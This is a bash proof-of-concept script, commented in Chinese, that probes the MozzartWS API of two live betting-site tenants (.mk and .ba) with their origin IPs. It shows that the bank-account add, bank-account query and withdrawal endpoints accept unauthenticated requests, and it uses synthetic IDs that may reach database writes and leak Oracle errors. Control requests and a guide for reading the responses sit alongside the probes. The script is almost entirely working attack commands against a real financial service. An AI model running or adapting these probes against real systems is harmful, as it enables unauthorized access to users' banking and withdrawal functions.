#!/usr/bin/env bash
# MozzartWS 银行账户/提款 handler 方法级鉴权漏配复现（mk 与 ba 双租户）
# 用法：bash mozzartws_bank_withdrawal_unauth.sh <API_HOST> <ORIGIN_IP>
#   例：bash mozzartws_bank_withdrawal_unauth.sh api.mozzartbet.mk 185.130.133.3
#       bash mozzartws_bank_withdrawal_unauth.sh api.mozzartbet.ba 37.77.169.18
set -u
H="${1:-api.<tenant>.mk}"; IP="${2:-<ORIGIN_IP>}"
C=(curl -sk --noproxy '*' --resolve "$H:443:$IP" -m 20)
B="https://$H/MozzartWS"
say(){ printf '\n=== %s ===\n' "$1"; }
hit(){ "${C[@]}" -o /tmp/o.$$ -w 'HTTP %{http_code} %{size_download}B\n' "$@"; head -c 400 /tmp/o.$$; echo; }

# 0) 基线：证明 POST 上确有 JWT 层（阴性对照）
say "0a 阴性对照 POST webuser-balance（期望 401/25B）"
"${C[@]}" -X POST "$B/external.json/webuser-balance" -H 'Content-Type: application/json' -d '{}' \
  -o /dev/null -w 'HTTP %{http_code} %{size_download}B\n'
say "0b 路由对照 GET 随机路径（期望 404/47B）"
"${C[@]}" "$B/zzq9f3a2c-nope" -o /dev/null -w 'HTTP %{http_code} %{size_download}B\n'

# 1) 银行账户新增：空体即进写处理器
say "1 POST external.json/add-bank-account {} （期望 500/78B 塞尔维亚语业务错误）"
hit -X POST "$B/external.json/add-bank-account" -H 'Content-Type: application/json' -d '{}'

# 1b) 合成会员号同样进入（处理器在身份校验前执行 DB 更新）
say "1b 同端点 + 合成标识（lcMemberId=-99999，全 0 卡号）"
hit -X POST "$B/external.json/add-bank-account" -H 'Content-Type: application/json' \
  -d '{"lcMemberId":-99999,"userId":-99999,"accountNumber":"00000000000000000000","iban":"00000000000000000000","bankName":"zzprobe","sessionId":"zzq9f3a2c-nonexistent"}'

# 2) 银行卡查询：进 handler 并真实执行 SQL（ORA-00942 外泄）
say "2 GET external.json/get-bank-accounts?userId=-99999 （期望 500/10KB 左右，含 ORA-00942）"
hit "$B/external.json/get-bank-accounts?userId=-99999"

# 3) 提款 handler：匿名 200 返业务语义
say "3 POST accountbalance/withdrawal-with-secret-answer {} （期望 200/71B FAIL JSON）"
hit -X POST "$B/accountbalance/withdrawal-with-secret-answer" -H 'Content-Type: application/json' -d '{}'

# 3b) 账户提款入口
say "3b POST external.json/account-withdrawal {} （期望 500/27B）"
hit -X POST "$B/external.json/account-withdrawal" -H 'Content-Type: application/json' -d '{}'

# 4) 反向对照：edit 类银行操作仍被 JWT 拦住 → 方法级漏配而非全站裸奔
say "4 反向对照 POST webuser/edit-bank-account（期望 401/25B）"
"${C[@]}" -X POST "$B/webuser/edit-bank-account" -H 'Content-Type: application/json' -d '{}' \
  -o /dev/null -w 'HTTP %{http_code} %{size_download}B\n'
say "4b 反向对照 POST webuser/editcard（期望 401/25B）"
"${C[@]}" -X POST "$B/webuser/editcard" -H 'Content-Type: application/json' -d '{}' \
  -o /dev/null -w 'HTTP %{http_code} %{size_download}B\n'

rm -f /tmp/o.$$
# 判读口径：
#   500 + 塞尔维亚语业务文案 / ORA-xxxxx / 200 + 业务 JSON  = 已穿过鉴权层进业务
#   401 25B「401: access control validation!」              = 被 JWT 层拦住
#   404 47B                                                 = 路由不存在（对照）
# 注意：500 里的 Tomcat 错误页本身就是 SQL 异常/表结构线索，别当噪声丢掉。